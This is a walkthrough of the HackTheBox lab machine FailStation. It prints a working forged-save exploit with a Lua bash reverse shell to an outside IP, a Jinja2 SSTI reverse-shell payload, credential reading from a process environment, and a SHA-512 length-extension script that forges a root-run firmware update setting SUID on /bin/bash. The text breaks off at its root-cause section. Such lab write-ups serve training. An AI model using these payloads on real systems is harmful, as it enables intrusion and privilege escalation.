---
layout: writeup-layout.njk
title: "HTB Machine: FailStation — Full Walkthrough"
icon: "/img/failstation/failstation.webp"
date: 2026-12-23
category: BOOT2ROOT
tags: ["writeups", "htb", "boot2root", "linux", "lua", "deserialization", "ssti", "length-extension" ]
tldr: "A downloadable desktop client hides a backend save-sync API built on a custom binary format. Reversing that format gives Lua code execution for a foothold, a leaked database credential leads to a Jinja2 SSTI for lateral movement, and a SHA-512 length-extension attack against a firmware update service delivers root."
description: "Full walkthrough of HackTheBox's FailStation (Medium): reverse-engineering a Rust client to find a hidden API and custom save format, chaining that into Lua code execution, pivoting through a leaderboard SSTI, and forging a firmware signature with a hash length-extension attack to get root."
---

| Field | Detail |
|---|---|
| **Author** | r3yshellz |
| **Platform / Difficulty** | HackTheBox Machine — Medium (845 xp) — Linux |
| **Machine Author** | ctrlzero |
| **Core Techniques** | Binary reverse engineering, insecure deserialization of a custom save format (Lua code injection), Jinja2 server-side template injection, database credential reuse, SHA-512 length-extension attack against a firmware signature, incron-based privilege escalation |


### Attack Chain Overview

```mermaid
graph LR
A[Nmap: only SSH + HTTP open] --> B[Web enum: static site + hidden client download]
B --> C[Reverse the Rust client: finds fsn vhost + FSSV save format]
C --> D[Forge an FSSV save with a Lua RCE chunk]
D --> E[Shell as www-data]
E --> F[DB creds in process env -> read leaderboard table]
F --> G[Jinja2 SSTI via display_name -> /api/v1/top]
G --> H[Shell as fs-leaderboard]
H --> I[SHA-512 length-extension on firmware manifest signature]
I --> J[Forged update dropped -> incron runs fw-verify as root]
J --> K[post_install sets SUID on /bin/bash -> root]
```

### <svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 6h16M4 12h12M4 18h16"/></svg> Simple Explanation

Think of this box as a chain of three doors, and every door was left unlocked in a different, sneaky way. The front door is a game-store website that looks static, but it ships a downloadable client, and that client's file format turns out to let you smuggle in a tiny script that the server runs for you — that gets you a low-privilege shell. Behind that shell sits a database credential just sitting in plain text in a process's environment variables, and following that credential leads to a second door: a leaderboard that renders player names through a template engine instead of treating them as plain text, so a "name" can actually be code — that gets you a second, slightly more privileged shell. The last door is a firmware updater that "signs" its update files by hashing a secret key together with the data, instead of using a proper signing scheme — and because of how that type of hash function works internally, anyone who sees one valid signed file can extend it with their own extra data and compute a matching signature, without ever knowing the secret. That lets you forge a fake firmware update that runs your own code as root.

---

## 1. Challenge Description

**Machine Information**
FailStation is an HTB machine with a medium Linux skill level, focusing on binary reversing and website exploitation
**Initial access info:**

| Component | Detail |
|---|---|
| Target | `10.129.69.60`, `10.129.69.113` The IP target changes in line with the review process and the reset of the HTB machine. (FailStation, HTB) |
| Initial Information | `<empty>` |
| Note | No challenge files were provided — just the credentials above, typical of a real-world pentest simulation |

## 2. Concepts You Need to Understand

- **Insecure deserialization:** When an application reads a file or network message and turns it back into live objects or executable logic without checking that the content is safe first. Here, the server does not just parse the uploaded save file — it executes a chunk of it as code. That is the difference between a parser and an interpreter: one reads data, the other obeys it.
- **Server-Side Template Injection (SSTI):** Happens when user-controlled text ends up inside a template engine's rendering step instead of being treated as plain data. Jinja2 (Python's templating library) will happily evaluate `{% raw %}{{ 7*7 }}{% endraw %}` as an expression if it is handed the text as a template rather than as a value — so if an attacker can control that text, they can control what the server executes.
- **Secret-prefix hashing vs. HMAC:** A tempting but broken way to "sign" data is `hash(secret + message)`. Hash functions like SHA-256/SHA-512 process data in fixed-size blocks and expose their entire internal state as the output digest. If you know one valid `(message, hash)` pair, you can resume the hashing computation from that exposed state and keep going — appending your own data and producing a valid hash for `secret + message + padding + your_data`, without ever learning the secret. This is called a **length-extension attack**, and it is exactly why real signing schemes use HMAC (`hmac.new(key, message)`), which is built specifically to resist it.
- **incron:** A filesystem-event version of cron — instead of running on a schedule, it watches a directory and runs a command whenever a file shows up (is created, modified, etc). If that command runs as root and the directory is writable by a lower-privileged account, then "I can write a file here" quietly becomes "I can run code as root."


## 3. Reconstructing the Thought Process (Recon & Analysis)

**What I saw first:** A target with a short port list and a website that looked like a parody game store.
**Initial hypothesis:** With so few open ports, the path to root almost certainly runs through the web application rather than through a service misconfiguration.
**Why that hypothesis made sense:** Only two ports were open at all, and one of them is SSH — which is not useful without credentials. That leaves the HTTP service as the only realistic way in.

#### Step 1 — Network Reconnaissance

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out what is actually running on the target before doing anything else.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ nmap -sCV <TARGET-IP>
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-22 03:16 +0000
Nmap scan report for 10.129.69.60 (10.129.69.60)
Host is up (0.022s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    nginx
|_http-title: FailStation: Play has absolute limits
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.23 seconds
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** Only two ports are open: SSH (22) and HTTP (80). With no credentials for SSH, the web application on port 80 is the only entry point worth pursuing. Whatever gets us a foothold is going to come out of that web service. Previously, I performed a quick full scan of 65,535 open ports, and the results still showed 2 open ports. So, we’ll proceed with an in-depth scan of those 2 ports.

#### Step 2 — Web Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find an actual attack surface on the web application, not just a page to look at.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Checking the site itself
![WEB INTERFACE1](/img/failstation/step1.webp)
![WEB INTERFACE2](/img/failstation/step2.webp)
![WEB INTERFACE3](/img/failstation/step3.webp)
![WEB INTERFACE4](/img/failstation/step4.webp)


The site is a fully static-looking storefront with a heavy game-store parody theme — fake titles like "Astro Bricked" and "Grand Theft Autoupdate VI" fill out a catalog page. It also exposes a sign-up/sign-in form, which is worth testing directly since it is the only interactive part of the page.

> Fingerprinting the stack
```bash
$ whatweb http://<TARGET-IP>/
```

> Brute-forcing hidden directories and files
```bash
$ feroxbuster -u http://<TARGET-IP>/ -x asp,aspx,ashx,asmx,config,txt,html,zip,bak,old \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

> Looking at the raw page source
```bash
$ curl -si http://<TARGET-IP>
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

Signing up and signing in through the form does not unlock any visible feature — it is a dead end on its own.

```text
http://10.129.69.60/ [200 OK] HTML5, HTTPServer[nginx], PasswordField[password], Title[FailStation: Play has absolute limits]
```
The frontend is served by nginx.

```text
403      GET       86l      320w     4030c   (auto-filtered 404-like response)
200      GET     1916l     3771w    34486c   http://10.129.69.60/css/styles.css
405      GET        0l        0w        0c   http://10.129.69.60/api/signout
401      GET        1l        3w       26c   http://10.129.69.60/api/me
200      GET    30619l   152350w  4194304c   http://10.129.69.60/downloads/failstation-client (truncated to size limit)
200      GET      777l     3348w    40367c   http://10.129.69.60/
[...dozens of 404s against /api/experiments* and similar guessed paths — no hits...]
```

Two things matter in that output: there is clearly an `/api/` backend behind this "static" site (`/api/me` returns `401`, not `404`; `/api/signout` returns `405`), and there is a large downloadable file at `/downloads/failstation-client`.

```html
<a class="link-quiet" href="/downloads/failstation-client" download>Get the client</a>
```
The frontend links to that same client download directly.

```text
await postJson(`/api/${signMode}`, fields);
fetch('/api/me')
```
The page's own JavaScript confirms the app talks to a JSON REST API (`/api/signup`, `/api/signin`, `/api/signout`, `/api/me`) for authentication.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** The website itself is just a static showcase — the sign-up/sign-in flow does not expose anything useful by itself. But it does two important things: it confirms a separate backend API exists, and it hands us a 4 MB downloadable client binary. That client is the real way in — the actual business logic (save handling, the custom file format, and whatever runs server-side) is designed to be reached only through it, not through the website.

## 4. Exploitation Process

#### Step 3 — Binary Analysis & Exploitation of Insecure Deserialization

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Reverse-engineer the downloadable client to recover its save format and hidden API, validate every assumption against the live server, and turn that into code execution as `www-data`.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Identify the client and extract what it leaks
```bash
$ file failstation-client
$ strings failstation-client | grep -iE "http|api|failstation|key|password|token|fssv"
$ echo "<TARGET-IP> failstation.htb fsn.failstation.htb" | sudo tee -a /etc/hosts
$ curl -si http://fsn.failstation.htb/
```
The binary is a stripped Rust GUI application (built on `egui`/`ureq`). We never actually need to run it — its embedded strings already reveal a second virtual host (`fsn.failstation.htb`), the full API map, a Lua save-logic template, and the exact parser error messages it expects back. That last part matters: those error strings turn the server into an oracle we can use to validate guesses about the save format.

> Authenticate and map the save API
```bash
$ curl -si -c www.cookies -X POST http://failstation.htb/api/signup \
    -H 'Content-Type: application/json' \
    -d '{"name":"pro","email":"pro@htb.htb","password":"Password123!"}'

$ SESS=$(awk '$6=="fs_session"{print $7}' www.cookies)

$ for p in /api/saves /api/saves/1 /api/me /api/signin; do
    printf "%-16s " "$p"
    curl -s -o /dev/null -w "%{http_code}\n" -H "Cookie: fs_session=$SESS" "http://fsn.failstation.htb$p"
  done
```
This maps out which endpoints actually exist on the `fsn` vhost before trying to use any of them.

> Recover the FSSV header and chunk framing by brute-forcing against the live parser
```python
# version.py — let the parser's own error messages reveal the supported version
text = b'-- probe\n'
def chunk5(d): return bytes([5]) + struct.pack('<I', len(d)) + d
for v in range(0, 10):
    p = b'FSSV' + struct.pack('<H', v) + chunk5(text)
    r = requests.post(URL, headers=H, data=p)
    print(v, r.status_code, r.text[:80])
```
```asm
526e2e: movzx eax, WORD PTR [r12+0x4]
526e34: cmp   ax, 0x2          ; disassembly confirms version == 2 (u16 LE)
```
The server's error strings confirm the format is `"FSSV" + u16 little-endian version=2`, and chunk framing is `[u8 type][u32 LE length][data]`, with chunk type 5 carrying Lua text.

> Find the length-prefix trap
```text
probe len=9    -> length bytes 09 00 00 00  (valid UTF-8)      -> passed the game check
full  len~700  -> length bytes BC 02 00 00  (0xBC invalid)     -> "not valid UTF-8"
L = 601389     -> length bytes 2D 2D 09 00  -> too big for nginx (413)
L = 11565      -> length bytes 2D 2D 00 00  -> valid UTF-8 ("--\0\0") AND small enough
```
The parser feeds its own 4-byte length prefix into the Lua source as if it were part of the text, and then UTF-8-validates the whole thing. Padding our Lua chunk to exactly 11,565 bytes makes those four length bytes read as `--\0\0` — which is itself a valid Lua comment, so it does not break the script, and it is valid UTF-8, so it passes the check.

> Weaponize the save and catch a shell
```python
# exploit.py (final, working)
import struct, requests, pathlib
sess = next(f.split('\t')[6] for f in pathlib.Path('www.cookies').read_text().splitlines()
            if len(f.split('\t')) >= 7 and f.split('\t')[5] == 'fs_session')
URL = "http://fsn.failstation.htb/api/saves/flapital"
H   = {"Cookie": f"fs_session={sess}", "Content-Type": "application/octet-stream"}
def chunk(t, d): return bytes([t]) + struct.pack('<I', len(d)) + d

L = 0x2D2D  # 11565 -> length bytes "--\0\0" (Lua comment + valid UTF-8)
logic = (
    '-- FailStation Cloud save logic for flapital\n'
    'local score = (save and save.score) or 0\n'
    'os.execute("bash -c \'bash -i >& /dev/tcp/10.10.15.134/4444 0>&1\'")\n'
    'return { score = score }\n'
).encode()
logic += b' ' * (L - len(logic))                 # pad to the magic length

payload = (b'FSSV' + struct.pack('<H', 2)
           + chunk(1, b'flapital')               # slug chunk (required by the game check)
           + chunk(5, logic))                    # Lua RCE chunk (must come last)
r = requests.post(URL, headers=H, data=payload)
print(r.status_code, r.text)
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
connect to [10.10.15.134] from (UNKNOWN) [10.129.69.60] 33402
www-data@failstation:/srv/failstation/dist$ whoami
www-data
www-data@failstation:/srv/failstation/dist$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** Everything traces back to one downloadable file. The stripped Rust client leaks a hidden `fsn` save vhost and reveals that saves are `FSSV` version-2 containers made of typed chunks — type 1 is a string holding the game's slug, type 5 is raw Lua logic the server executes. Each piece of the format was validated step by step against the server's own error messages: magic bytes accepted, version brute-forced to 2 and confirmed in the disassembly, chunk framing confirmed, and the confusing "invalid UTF-8" error traced back to the length prefix itself leaking into the Lua source, fixed by choosing a chunk length (11,565 bytes) whose little-endian bytes form a valid UTF-8 Lua comment. The final piece — a "different game" error — came from disassembly showing the slug has to live in its own type-1 chunk rather than inside the Lua text. Because the server runs that Lua with no sandboxing, `os.execute` gives us a shell as `www-data`.

#### Step 4 — Post-Exploitation Enumeration

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Look for credentials or a vulnerability that lets us escalate beyond `www-data`.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Stabilize the shell
```bash
www-data@failstation:/srv/failstation/dist$ python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then: stty raw -echo; fg, then press Enter twice
www-data@failstation:/srv/failstation/dist$ export TERM=xterm-256color
```

> Map local network services and running processes
```bash
www-data@failstation:~$ ss -tulnp
www-data@failstation:~$ ps aux
```

> Read environment variables from a running process
```bash
www-data@failstation:~$ cat /proc/<PID>/environ | tr '\0' '\n'
```
The PID will differ between target instances, so check `ps aux` first to identify the right process before running this.

> Check whether the leaked database credential actually works
```bash
www-data@failstation:~$ mysql -u fsn -p'<REDACTED>' -h 127.0.0.1 failstation
www-data@failstation:~$ python3 -c "import pymysql; print('pymysql OK', pymysql.__version__)"
```
The `mysql` client is not installed on the box, but the `pymysql` Python module is available, so that is the way in instead.

> Enumerate the database structure before touching any data
```bash
www-data@failstation:~$ python3 -c "
import pymysql
c=pymysql.connect(host='127.0.0.1',user='fsn',password='<REDACTED>',database='failstation')
cur=c.cursor()
cur.execute('SHOW TABLES')
for t in cur.fetchall(): print(t[0])
cur.execute('DESCRIBE leaderboard')
for col in cur.fetchall(): print(col)
c.close()
"
```
Looking at the schema before querying real rows matters: we need to know which columns are attacker-reachable strings before deciding what to do with them.

> Probe local-only ports found earlier
```bash
www-data@failstation:~$ for port in 8080 8081 9000; do
  for path in / /api /api/health /api/leaderboard /api/scores /api/v1/top /leaderboard /health; do
    echo "=== $port$path ==="
    curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:$port$path
  done
done
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
tcp   LISTEN 0      128        127.0.0.1:8080      0.0.0.0:*
tcp   LISTEN 0      128        127.0.0.1:8081      0.0.0.0:*    users:(("fsn",pid=1942,fd=10))
tcp   LISTEN 0      128        127.0.0.1:9000      0.0.0.0:*
```
```text
fs-lead+    1430  ... /usr/bin/python3 /opt/fs-leaderboard/app.py
www-data    1936  ... /srv/failstation/dist/fsn
```
Three internal-only ports are listening, and one process stands out: a separate `fs-leaderboard` service running as its own user.

```text
DATABASE_URL=mysql://fsn:<REDACTED>@127.0.0.1:3306/failstation
BIND_ADDR=127.0.0.1:8081
```
The `fsn` process's own environment contains the database credential in plain text.

```text
games
leaderboard
saves
sessions
```
The credential works, and gives read/write access to four tables.

```text
('user_id', 'bigint(20) unsigned', 'NO', 'PRI', None, '')
('game_id', 'bigint(20) unsigned', 'NO', 'PRI', None, '')
('display_name', 'varchar(190)', 'NO', '', None, '')
('score', 'varchar(190)', 'NO', '', None, '')
('rank_score', 'bigint(20) unsigned', 'NO', '', '0', '')
```
`display_name` is a 190-character string field, which is exactly the kind of column worth watching: it is text, not a number, and its name strongly suggests it gets displayed somewhere.

```text
=== 9000/api/v1/top ===
200
```
```json
{
  "flapital":    { "entries": [{"line": "#1 NeonJester81 — 1775 pts", "name": "NeonJester81", "rank": 1, "score": "1775"}, "..."], "title": "Flapital" },
  "pay2slither": { "entries": [{"line": "#1 VortexPro11 — 11931 pts", "name": "VortexPro11", "rank": 1, "score": "11931"}, "..."], "title": "Pay2Slither" }
}
```
The `line` field (`#1 NeonJester81 — 1775 pts`) is clearly built server-side from `name` and `score`, which match the leaderboard table's columns exactly.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** The chain from here is: the `fsn` service's own environment hands us a working database credential, which we can only use through `pymysql` since no MySQL client is installed. The `leaderboard` table has a string column, `display_name`, that is both directly attacker-writable (we have database access) and gets rendered into a public-facing API response at `127.0.0.1:9000/api/v1/top`, served by the separate `fs-leaderboard` process. If that rendering step uses a template engine on `display_name` instead of treating it as plain text, that is a server-side template injection waiting to happen.

#### Step 5 — SSTI Exploitation and Lateral Movement

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Confirm and weaponize the suspected template injection to get a shell as `fs-leaderboard`.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Write the top-scoring row's display_name with a minimal SSTI probe
```python
import pymysql
conn = pymysql.connect(host='127.0.0.1', user='fsn', password='<REDACTED>', database='failstation')
cur = conn.cursor()
cur.execute("SELECT user_id, game_id FROM leaderboard WHERE game_id=1 ORDER BY rank_score DESC LIMIT 1")
uid, gid = cur.fetchone()
cur.execute("UPDATE leaderboard SET display_name=%s, score='999999', rank_score=999999 "
            "WHERE user_id=%s AND game_id=%s", ("{% raw %}{{7*7}}{% endraw %}", uid, gid))
conn.commit()
```
Pushing the change through the top row's `rank_score` guarantees it will appear first in the rendered list, making the result easy to spot.

> Trigger the render and read it back
```bash
www-data@failstation:~$ curl -s http://127.0.0.1:9000/api/v1/top
```

> Escalate the probe to command execution
```python
payload = "{% raw %}{{cycler.__init__.__globals__.os.popen('id').read()}}{% endraw %}"
# ... same update query, with payload in place of "{% raw %}{{7*7}}{% endraw %}"
```

> Get a reverse shell
```bash
# listener first
$ rlwrap nc -lvnp 4445
```
```python
payload = (
    "{% raw %}{{cycler.__init__.__globals__.os.popen({% endraw %}"
    f"'bash -c \"bash -i >& /dev/tcp/{IP}/{PORT} 0>&1 &\"'"
    "{% raw %}).read()}}{% endraw %}"
)
assert len(payload) <= 190   # must fit the display_name column
# ... same update query, then: curl -s http://127.0.0.1:9000/api/v1/top >/dev/null  (to trigger it)
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
1 '{% raw %}{{7*7}}{% endraw %}' → '#1 49 — 999999 pts'
```
The expression evaluated to `49` instead of being shown as literal text — confirmed server-side template injection, powered by Jinja2's `cycler` builtin.

```text
#1 uid=987(fs-leaderboard) gid=986(fs-leaderboard) groups=986(fs-leaderboard),987(fs-svcs) — 999999 pts
```
`os.popen('id')` ran under the `fs-leaderboard` account, not `www-data` — a different, more interesting user to be.

```text
connect to [10.10.15.134] from (UNKNOWN) [10.129.69.113] 56142
fs-leaderboard@failstation:/opt/fs-leaderboard$ whoami
fs-leaderboard
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** The `fs-leaderboard` service renders `display_name` by passing it through Jinja2 instead of simple string formatting, so any value we can write into that column becomes executable template code the moment someone (or the API itself) requests the leaderboard. Because `cycler` is a Jinja2 builtin that exposes a path to Python's global namespace, we can reach `os.popen` directly without needing Flask's `config`/`self.__init__` tricks. That gives us command execution as `fs-leaderboard`, a separate account from `www-data` — a genuine lateral move, not just the same shell again.

#### Step 6 — Privilege Escalation to Root

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find a path from `fs-leaderboard` to root.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> Stabilize the shell again
```bash
fs-leaderboard@failstation:~$ python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then: stty raw -echo; fg, then press Enter twice
fs-leaderboard@failstation:~$ export TERM=xterm-256color
```

> Investigate the groups this account belongs to
```bash
fs-leaderboard@failstation:~$ cat /etc/group | grep -E '986|987'
fs-leaderboard@failstation:~$ find / -group fs-svcs -type d -writable 2>/dev/null
fs-leaderboard@failstation:~$ ls -la /var/lib/failstation/updates/incoming/
fs-leaderboard@failstation:~$ ps aux | grep -E 'incron|fw-verify|failstation'
fs-leaderboard@failstation:~$ cat /etc/incron.d/fw-verification 2>/dev/null
fs-leaderboard@failstation:~$ cat /usr/local/sbin/fw-verify
```
This account is a member of `fs-svcs`, a group that owns write access to a directory being watched by `incrond` (root's filesystem-event cron), which runs `/usr/local/sbin/fw-verify` whenever a new file appears there. That script verifies and installs signed "firmware" update bundles — as root.

Reading `fw-verify` line by line turns up the real bug: the manifest's signature is computed as `hashlib.sha512(key + manifest).hexdigest()` and compared with `hmac.compare_digest`. Using `hmac.compare_digest` for the comparison is good practice (it avoids timing attacks), but the signature itself is not an HMAC — it is a plain SHA-512 hash of `key` concatenated with the data. That construction is vulnerable to a length-extension attack: given one valid `(manifest, signature)` pair, anyone can compute a valid signature for `manifest + padding + extra_data`, without ever knowing `key`. (The firmware's own signature, by contrast, *is* computed with real `hmac.new(key, fw_data, hashlib.sha512)` — that one is safe, so the attack has to go through the manifest instead.) The verifier also parses the manifest by searching for the *last* `{` character in the file (`jget`), so appended JSON silently overrides the original fields.

A second detail from the source matters for later: `fw-verify` reads a `post_install` field from the manifest and runs it with `os.path.join(extraction_dir, post_install)` — which only works if `post_install` is a relative path.

> Forge a signed update using a SHA-512 length-extension attack
```python
# root_exploit.py
import tarfile, json, os, shutil, io, sys

SRC = "/opt/failstation/firmware/firmware-14.10.fsup"   # a legitimately signed bundle found on the box
INCOMING = "/var/lib/failstation/updates/incoming"
OUT = "/tmp/pwn.fsup"
KEY_LEN = int(sys.argv[1]) if len(sys.argv) > 1 else 16   # hinted by a source comment: "os.urandom(16)"

# SHA-512 length-extension implementation
K = [ ... ]   # standard SHA-512 round constants
MASK = (1 << 64) - 1
def rotr(x, n): return ((x >> n) | (x << (64 - n))) & MASK

def compress(state, block):
    # standard SHA-512 compression function, one 128-byte block at a time
    ...

def sha_pad(msg_len):
    zero = (112 - (msg_len + 1) % 128) % 128
    return b'\x80' + b'\x00' * zero + (msg_len * 8).to_bytes(16, 'big')

def extend(sig_hex, orig_len, append):
    # treat the known signature as the hash's internal state and keep hashing from there
    state = [int(sig_hex[i*16:(i+1)*16], 16) for i in range(8)]
    glue = sha_pad(orig_len)
    total_before_final = orig_len + len(glue) + len(append)
    data = append + sha_pad(total_before_final)
    for i in range(0, len(data), 128):
        state = compress(state, data[i:i+128])
    return ''.join(f'{x:016x}' for x in state)

# read a known-good bundle as our starting point
with tarfile.open(SRC, 'r:*') as t:
    M = t.extractfile('manifest.json').read().strip()
    sig = t.extractfile('manifest.signature').read().decode().strip()
    fw = t.extractfile('firmware').read()
    fw_sig = t.extractfile('firmware.signature').read().decode().strip()

orig_len = KEY_LEN + len(M)

# the JSON we want fw-verify to actually see (jget reads the LAST '{' in the file)
X = json.dumps({
    "name": "pwn", "version": "14.11", "fw_verification": "x",
    "post_install": "pwn.sh"   # must be a relative path — see fw-verify's os.path.join behavior
}, separators=(',', ':')).encode()

new_manifest = M + sha_pad(orig_len) + X
new_sig = extend(sig, orig_len, X)   # valid signature for the extended manifest, no key needed

payload = b"#!/bin/sh\nchmod +s /bin/bash\ncp /root/root.txt /tmp/root.txt\nchmod 644 /tmp/root.txt\n"

def add(t, name, data, mode=0o644):
    ti = tarfile.TarInfo(name); ti.size = len(data); ti.mode = mode
    t.addfile(ti, io.BytesIO(data))

with tarfile.open(OUT, 'w') as t:
    add(t, 'manifest.json', new_manifest)
    add(t, 'manifest.signature', new_sig.encode())
    add(t, 'firmware', fw)                          # unchanged — its signature is real HMAC, don't touch it
    add(t, 'firmware.signature', fw_sig.encode())
    add(t, 'pwn.sh', payload, mode=0o755)            # packaged inside the bundle, relative path

shutil.copyfile(OUT, os.path.join(INCOMING, 'pwn.fsup'))
```

```bash
fs-leaderboard@failstation:/tmp$ python3 root_exploit.py 16
fs-leaderboard@failstation:/tmp$ sleep 2
fs-leaderboard@failstation:/tmp$ /bin/bash -p
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
-rwsr-sr-x 1 root root 1298416 Jul 12 12:58 /bin/bash

bash-5.2# whoami
root
bash-5.2# cat /root/root.txt
<REDACTED>
```

```text
fs-leaderboard@failstation:~$ cat user.txt
<REDACTED>
fs-leaderboard@failstation:~$ id
uid=987(fs-leaderboard) gid=986(fs-leaderboard) groups=986(fs-leaderboard),987(fs-svcs)
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** `fs-leaderboard` belongs to `fs-svcs`, a group with write access to the directory `incrond` watches on root's behalf. The firmware verifier signs manifests with `sha512(key + manifest)` instead of HMAC, which is exactly the construction a length-extension attack breaks: starting from one valid signed bundle, we can append our own JSON (overriding `post_install` to point at a script we control) and compute a matching signature without ever learning the key. We leave the firmware payload and its signature untouched, since that one really is HMAC-protected and would fail if tampered with. Dropping the forged bundle into the watched directory makes `incrond` run `fw-verify` as root; it accepts our forged signature, extracts our script, and runs it with root privileges — flipping the SUID bit on `/bin/bash`, which hands us a root shell on demand.

### Exploit / Solver Script (full chain summary)

```text
1. Reverse failstation-client to recover the hidden fsn vhost and the FSSV save format.
2. Forge an FSSV v2 save with a Lua payload (os.execute) -> reverse shell as www-data.
3. Read the fsn process's environment for the MySQL credential; enumerate the leaderboard table.
4. Inject a Jinja2 SSTI payload into leaderboard.display_name, trigger it via /api/v1/top -> shell as fs-leaderboard.
5. SHA-512 length-extension attack on the firmware manifest's signature to inject a malicious post_install field.
6. Drop the forged bundle in the incron-watched directory -> fw-verify runs as root -> SUID bash -> root.
```

## 5. Failed Attempts & Lessons Learned

| Attempt | Why it failed | Lesson |
|---|---|---|
| Sending only the type-5 (Lua) FSSV chunk, with no slug chunk | The parser checks the save's game ownership against a slug carried in a separate type-1 chunk, which was missing — server replied "different game" | Confirm the full chunk structure from disassembly before assuming only the "interesting" chunk matters |
| Padding the Lua chunk to an arbitrary length (e.g. 601,389 bytes) | The 4-byte length prefix itself gets fed into the UTF-8 validator, and the oversized body also tripped nginx's request-size limit (413) | The chunk length has to satisfy two constraints at once: its little-endian bytes must be valid UTF-8, and the body must stay under nginx's limit |
| Setting `post_install` to an absolute path (`/tmp/pwn.sh`) in the forged manifest | `fw-verify` builds the execution path with `os.path.join(extraction_dir, post_install)`; Python's `os.path.join` discards the first argument whenever the second one is absolute, so it looked for a file that was never shipped | Always use a relative path, and package the payload inside the signed bundle itself |

## 6. Root Cause

Three separate trust failures chain together into full compromise:

1. The save-import endpoint executes a chunk of the uploaded file as Lua code with unrestricted access to `os.execute`, instead of treating the save as inert data. That is insecure deserialization with a built-in code-execution primitive.
